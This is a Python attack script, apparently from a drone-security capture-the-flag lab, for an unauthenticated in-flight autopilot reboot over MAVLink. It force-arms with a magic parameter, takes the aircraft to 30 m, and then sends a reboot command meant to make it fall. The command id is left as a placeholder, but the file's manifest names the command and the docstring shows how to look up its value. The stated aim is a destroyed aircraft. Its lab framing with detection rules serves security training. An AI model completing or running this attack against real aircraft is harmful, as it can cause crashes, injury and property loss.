#!/usr/bin/env python3
"""
reboot_in_flight.py -- restart the flight controller of a flying aircraft.

STATUS: BROKEN ON PURPOSE. It runs, it gets the aircraft into the air, and then
it sends a command the vehicle does not understand. Everything except that one
command is written for you. Fixing it is the exercise.

WHAT IT ALREADY DOES
  heartbeat, force-arm with the magic from mid_air_disarm.py, NAV_TAKEOFF,
  and it waits until the telemetry says the aircraft is actually up there.
  None of that needs touching.

WHAT IS WRONG
  REBOOT_CMD and REBOOT_PARAM1 below are placeholders. As shipped the vehicle
  answers MAV_RESULT_UNSUPPORTED, which is the autopilot saying "I have never
  heard of that command".

HOW TO FIND THE RIGHT ONE
  Do not guess the number and do not copy it out of a blog post. pymavlink
  ships the entire MAV_CMD enum, so read it:

    python -c "from pymavlink.dialects.v10 import ardupilotmega as m; \\
      print('\\n'.join(sorted(e.name for e in m.enums['MAV_CMD'].values())))"

  One of those names is about rebooting and shutting down an autopilot. Find
  it, then get its value:

    python -c "from pymavlink.dialects.v10 import ardupilotmega as m; \\
      print(m.MAV_CMD_<THE_NAME_YOU_FOUND>)"

  That is half the job. The other half is the parameters: this command does
  nothing useful with a default parameter block, because param1 SELECTS WHAT
  TO RESTART and 0 means "nothing". The vehicle will cheerfully answer
  ACCEPTED and keep flying. Read what the values mean:

    https://mavlink.io/en/messages/common.html   (search for the command name)
    python -c "from pymavlink.dialects.v10 import ardupilotmega as m; \\
      print(m.enums['MAV_CMD'][<value>].description)"

  Getting ACCEPTED is not the objective. The objective is a destroyed aircraft.

WHY THIS ATTACK MATTERS MORE THAN THE DISARM
  A disarm is at least a command about flying, and a vendor can argue about
  guarding it. This one is maintenance plumbing: it exists so a technician can
  reboot a board on a bench, and nothing in the protocol or the firmware knows
  the difference between a bench and 30 metres. The aircraft is not shot down,
  it is rebooted, and it falls while it boots.

WHEN IT WORKS
  1. set todo=False in the MANIFEST below
  2. python ctf.py record reboot-in-flight
  3. python ctf.py detect pcaps/reboot-in-flight.pcap     R5, R6, R7 must fire
  4. python -m pytest -k reboot

Run:  python ctf.py attack reboot-in-flight
"""
from __future__ import annotations

from pymavlink.dialects.v10 import ardupilotmega as mavlink

from attacks._harness import Link, result_name
from attacks._manifest import Manifest

MANIFEST = Manifest(
    id="reboot-in-flight",
    objective="reboot-in-flight",
    title="Unauthenticated in-flight autopilot reboot",
    impact="Total loss of control for the duration of a boot cycle, which is "
           "longer than the aircraft's remaining flight time. Same outcome as "
           "a motor cut, reached through a maintenance command that no safety "
           "review treats as flight-critical.",
    mav_msgs=(0, 76),
    mav_cmds=(400, 22),          # update this once your command is in the air
    preconditions=("reachable MAVLink endpoint", "aircraft airborne"),
    expected_ack="COMMAND_ACK(77) ACCEPTED, then the downlink stops",
    class_ref="MAV_CMD_PREFLIGHT_REBOOT_SHUTDOWN accepted in flight",
    mode="fix",
    todo=True,
    tags=("command-injection", "no-auth", "destructive", "maintenance-command"),
)

TAKEOFF_ALT = 30.0
CUT_ABOVE = 25.0

# ----------------------------------------------------------------------------
# THESE TWO LINES ARE THE EXERCISE. Everything else in this file works.
REBOOT_CMD = 0          # TODO: the MAV_CMD that restarts an autopilot
REBOOT_PARAM1 = 0       # TODO: which thing to restart. 0 restarts nothing.
# ----------------------------------------------------------------------------


def run(link: Link) -> None:
    link.wait_heartbeat()

    # --- get it airborne. Lifted straight from mid_air_disarm.py ------------
    res = link.arm(force=True)
    link.log(f"arm (param2 = 21196)    -> {result_name(res)}")
    if res != mavlink.MAV_RESULT_ACCEPTED:
        link.log("could not arm; aborting")
        return

    res = link.takeoff(TAKEOFF_ALT)
    link.log(f"NAV_TAKEOFF {TAKEOFF_ALT:.0f} m        -> {result_name(res)}")
    link.pump(25.0, until=lambda l: l.alt >= CUT_ABOVE)
    link.log(f"airborne at {link.alt:.1f} m")
    if link.alt < CUT_ABOVE:
        link.log("never reached altitude; aborting")
        return

    # --- the part that does not work ----------------------------------------
    res = link.command(REBOOT_CMD, REBOOT_PARAM1)
    link.log(f"command {REBOOT_CMD} param1={REBOOT_PARAM1} -> "
             f"{result_name(res)}")

    if res == mavlink.MAV_RESULT_UNSUPPORTED:
        link.log("")
        link.log("the autopilot does not know that command id. that is the")
        link.log("exercise: read the MAV_CMD enum pymavlink already ships and")
        link.log("find the one that reboots an autopilot. see this file's")
        link.log("docstring for the exact one-liner.")
        return
    if res == mavlink.MAV_RESULT_ACCEPTED and not _check(link):
        link.log("")
        link.log("ACCEPTED, and the aircraft is still flying. an ACK means the")
        link.log("command was understood, not that it did anything. check what")
        link.log("param1 selects.")
        return

    link.pump(10.0, until=lambda l: MANIFEST.objective in l.flags)
    if MANIFEST.objective in link.flags:
        link.log(f"objective complete: {link.flags[MANIFEST.objective]}")


def _check(link: Link) -> bool:
    """Did anything actually happen? Give the aircraft a moment to answer."""
    link.pump(3.0, until=lambda l: MANIFEST.objective in l.flags
              or "CRASH" in " ".join(l.statustexts))
    return bool(link.flags) or any("CRASH" in t for t in link.statustexts)


if __name__ == "__main__":
    import pathlib
    import sys
    sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent.parent))
    link = Link()
    try:
        run(link)
    finally:
        link.close()
